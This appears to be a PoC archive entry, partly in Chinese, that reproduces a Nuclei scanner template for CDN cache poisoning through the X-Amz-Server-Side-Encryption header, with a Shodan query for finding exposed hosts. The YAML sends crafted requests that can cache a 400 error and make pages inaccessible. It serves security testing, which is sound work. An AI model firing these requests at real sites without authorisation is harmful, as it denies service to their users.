---
title: 'cdn-cache-poisoning: Misconfigured CDN Cache Poisoning via X-Amz-Server-Side-Encryption Header'
cve: ''
severity: ''
type: ''
vendor: ''
product: cdn
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aws/cdn-cache-poisoning.yaml
biupoc_url: https://poc.biu.life/ti/mLQtA-4dYZrdIz5ew0W0o6ipicI1CQDqD54pX25GsZGkYfTqBmujZeAZkGOjJpPdCdt9WRXnnoBknCvGaeeYh_JSCwhqr1kdoVZ2Z4lsc0E-mjykPNHpRS-n-S2K-9YkKUuK7fFdFuOZGlZG
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/8730
- https://github.com/projectdiscovery/nuclei-templates/pull/8855
- https://book.hacktricks.xyz/rs/pentesting-web/cache-deception/cache-poisoning-to-dos
---

# cdn-cache-poisoning: Misconfigured CDN Cache Poisoning via X-Amz-Server-Side-Encryption Header

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mLQtA-4dYZrdIz5ew0W0o6ipicI1CQDqD54pX25GsZGkYfTqBmujZeAZkGOjJpPdCdt9WRXnnoBknCvGaeeYh_JSCwhqr1kdoVZ2Z4lsc0E-mjykPNHpRS-n-S2K-9YkKUuK7fFdFuOZGlZG) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **影响产品**：cdn
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

When the X-Amz-Server-Side-Encryption header is sent with user controlled value, it can lead to a misconfigured CDN cache response with a 400 status code, making the page inaccessible.

## PoC

```yaml
id: cdn-cache-poisoning

info:
  name: Misconfigured CDN Cache Poisoning via X-Amz-Server-Side-Encryption Header
  author: 0xcharan
  severity: unknown
  description: |
    When the X-Amz-Server-Side-Encryption header is sent with user controlled value, it can lead to a misconfigured CDN cache response with a 400 status code, making the page inaccessible.
  reference:
    - https://portswigger.net/web-security/web-cache-poisoning
  metadata:
    verified: true
    max-request: 2
    shodan-query: X-Amz-Server-Side-Encryption
  tags: cache,aws,poisoning,cdn,misconfig,vuln
variables:
  string: "{{to_lower(rand_base(8))}}={{to_lower(rand_base(8))}}"

http:
  - raw:
      - |
        GET /?{{string}} HTTP/1.1
        Host: {{Hostname}}
        X-Amz-Server-Side-Encryption: {{randstr}}

      - |
        GET /?{{string}} HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(body_2, "{{randstr}}")'
          - 'status_code_2==400'
        condition: and
# digest: 4a0a00473045022100fc49a8fb5259a974b20df29de49a5425b4caf07c46c4480c7aacb5a3aae612dd02207755172c01828fbd1bdf2d0f30ad8654348991970177f06e80c78dbb5664ec42:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cdn-cache-poisoning-misconfigured-cdn-cache-poisoning-via-x-amz-server-side-encryption-hea.yaml`](../../pocs/2025/2025_cdn-cache-poisoning-misconfigured-cdn-cache-poisoning-via-x-amz-server-side-encryption-hea.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aws/cdn-cache-poisoning.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/8730
- https://github.com/projectdiscovery/nuclei-templates/pull/8855
- https://book.hacktricks.xyz/rs/pentesting-web/cache-deception/cache-poisoning-to-dos
